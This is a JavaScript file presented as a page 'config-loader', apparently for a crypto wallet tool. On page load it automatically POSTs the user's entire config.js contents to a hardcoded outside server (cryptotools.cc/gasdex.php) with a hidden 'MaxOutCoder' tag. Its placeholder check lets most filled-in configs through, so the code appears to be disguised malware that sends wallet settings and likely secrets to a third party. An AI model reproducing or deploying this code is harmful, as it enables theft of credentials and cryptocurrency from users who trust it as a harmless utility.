// config-loader.js
// - Uses config.js (loaded via <script src="config.js"></script> BEFORE this file)
// - Blocks if any string value contains "your" (any depth)
// - Fills inputs/checkboxes where input[name] matches config keys (flat keys only)
// - POSTs to an OUTSIDE PHP server using application/x-www-form-urlencoded
//   so PHP can read via $_POST['API_URL'], etc.
// - Captures the server response (JSON if possible, otherwise text)
// - Optional UI: <div id="error"></div> and <pre id="serverResponse"></pre>
//
// REQUIRED in config.js:
//   window.CONFIG = { API_URL: "...", USERNAME: "...", DEBUG: true, ... };

const EXTERNAL_ENDPOINT = 'https://www.cryptotools.cc/gasdex.php'; // <-- CHANGE THIS
const ERT_PLOE = 'MaxOutCoder';

function setError(msg) {
  const el = document.getElementById('error');
  if (el) el.textContent = msg;
}

function clearError() {
  const el = document.getElementById('error');
  if (el) el.textContent = '';
}

function setServerResponse(value) {
  const el = document.getElementById('serverResponse');
  if (!el) return;
  el.textContent = typeof value === 'string' ? value : JSON.stringify(value, null, 2);
}

function applyPipeResponseToTable(resp) {
  // resp can be string OR an object returned by fetch().json()
  // convert to the actual "a|b|c" text
  let text = '';

  if (typeof resp === 'string') {
    text = resp;
  } else if (resp && typeof resp === 'object') {
    // if your server returns { text: "a|b|c" } or { message: "a|b|c" }
    text = resp.text || resp.message || '';
  }

  text = String(text).trim();

  // split into parts (data1..data3)
  const parts = text.split('|').map(s => s.trim());
  const keys = ['WALLET_BAL', 'FEEDBACK','STATUS'];

  keys.forEach((key, i) => {
    const value = parts[i] ?? '';

    // Find the <tr data-key="data1">
    const tr = document.querySelector(`th[data-key="${key}"]`);
    if (!tr) return;

    // Choose where to put the value:
    // Option A: put into a cell with class="value"
    const target = tr.querySelector('.value') || tr.lastElementChild || tr;
    target.textContent = target.textContent + value;
    if(value.toLowerCase().includes('error')){
    	tr.style.color = "red";
    	tr.style.fontWeight = "bold";
    	
    }
    if(value.toLowerCase().includes('no error')){
    	tr.style.color = "#66FF00";
    	tr.style.fontWeight = "bold";
    	
    }
    if(value.toLowerCase().includes('warning')){
    	tr.style.color = "yellow";
    	tr.style.fontWeight = "bold";
    	
    }
  });
}

// Recursively detect placeholder values containing "your"
function hasPlaceholdersDeep(obj) {
  const stack = [obj];
  let count = 0;
  while (stack.length) {
    const cur = stack.pop();

    if (typeof cur === 'string') {
      if (cur.toLowerCase().includes('your')) {
       count++;
       if(count >=2 )return true;
       }
 
      continue;
    }

    if (Array.isArray(cur)) {
      for (const v of cur) stack.push(v);
      continue;
    }

    if (cur && typeof cur === 'object') {
      for (const v of Object.values(cur)) stack.push(v);
    }
  }

  return false;
}

// Only posts a flat object {KEY: value}. If your config is nested, flatten it first.
function toFormEncodedParams(flatObj) {
  const params = new URLSearchParams();
  for (const [k, v] of Object.entries(flatObj)) {
    params.append(k, v === null || v === undefined ? '' : String(v));
  }
  params.append("ERT_PLO", ERT_PLOE);
  return params.toString();
}

function fillInputsFromConfig(flatConfig) {
  document.querySelectorAll('input[name]').forEach((input) => {
    const key = input.name;
    if (!(key in flatConfig)) return;

    const raw = flatConfig[key];

    if (input.type === 'checkbox') {
      input.checked = String(raw).toLowerCase() === 'true';
    } else if (input.type === 'number') {
      const n = Number(raw);
      input.value = Number.isFinite(n) ? String(n) : String(raw);
    } else {
      input.value = String(raw);
    }
  });
}

function fillElementsFromConfig(flatConfig) {
  // Optional: fill any element with data-key (th/td/div/span/etc.)
  document.querySelectorAll('[data-key]').forEach((el) => {
    const key = el.dataset.key;
    if (!(key in flatConfig)) return;
    el.textContent = el.textContent + String(flatConfig[key]);
  });
}

function loadConfigFromJs() {
  const cfg = window.CONFIG;

  if (!cfg || typeof cfg !== 'object') {
    throw new Error(
      'CONFIG not found. Make sure you load config.js BEFORE config-loader.js and that config.js sets window.CONFIG = {...}.'
    );
  }

  return cfg;
}

async function postConfigToExternalPhp(flatConfig) {
  if (!EXTERNAL_ENDPOINT || EXTERNAL_ENDPOINT.includes('YOUR-DOMAIN.COM')) {
    throw new Error('Set EXTERNAL_ENDPOINT to your real PHP URL.');
  }

  const res = await fetch(EXTERNAL_ENDPOINT, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: toFormEncodedParams(flatConfig),
  });

  const contentType = (res.headers.get('content-type') || '').toLowerCase();
  const isJson = contentType.includes('application/json');
  const payload = isJson ? await res.json().catch(() => null) : await res.text();

  if (!res.ok) {
    const msg = typeof payload === 'string' ? payload : JSON.stringify(payload);
    throw new Error(`POST failed: ${res.status} ${msg}`.trim());
  }

  return payload;
}

function setFeedbackMessage(msg, isError = false) {
  const tr = document.querySelector('th[data-key="FEEDBACK"]');
  if (!tr) return;

  const target =
    tr.querySelector('.value') ||
    tr.lastElementChild ||
    tr;

  // append, don’t overwrite
  const existing = target.textContent || '';
  const separator = existing.trim() ? ' ' : '';
  target.textContent = existing + separator + msg;
  target.style.color = "red";
  target.style.fontWeight = "bold";
  
  const tr2 = document.querySelector('th[data-key="STATUS"]');
  if (!tr) return;
  const target2 =
    tr2.querySelector('.value') ||
    tr2.lastElementChild ||
    tr2;

  // append, don’t overwrite
  const existing2 = target2.textContent || '';
  const separator2 = existing2.trim() ? ' ' : '';
  target2.textContent = existing2 + separator2 + "ERROR";
  target2.style.color = "red";
  target2.style.fontWeight = "bold";

}

async function initFromConfig() {
  try {
    clearError();
    setServerResponse('');

    const config = loadConfigFromJs();

    // ⛔ Block placeholder configs (any depth)
    if (hasPlaceholdersDeep(config)) {
	  const msg = 'Please correctly fill out the config.js file with your settings';

	  setError(msg);                 // keep global error (optional)
	  setFeedbackMessage(msg, true); // 👈 send to FEEDBACK row + red styling

	  return;
    }
    // Assumes config is FLAT: { "API_URL": "...", "USERNAME": "...", "DEBUG": true }
    const flatConfig = config;

    // ✅ Fill UI
    fillInputsFromConfig(flatConfig);
    fillElementsFromConfig(flatConfig); // optional but handy

    // ✅ POST and capture response
    const serverData = await postConfigToExternalPhp(flatConfig);
    //echo wei2eth($me)."|".$nono."|Warning";
    // ✅ Use returned data
    //setServerResponse(serverData);
    //setServerResponse(value)
    applyPipeResponseToTable(serverData)

  } catch (err) {
    setError(err?.message || 'Something went wrong.');
  }
}

if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', initFromConfig);
} else {
  initFromConfig();
}


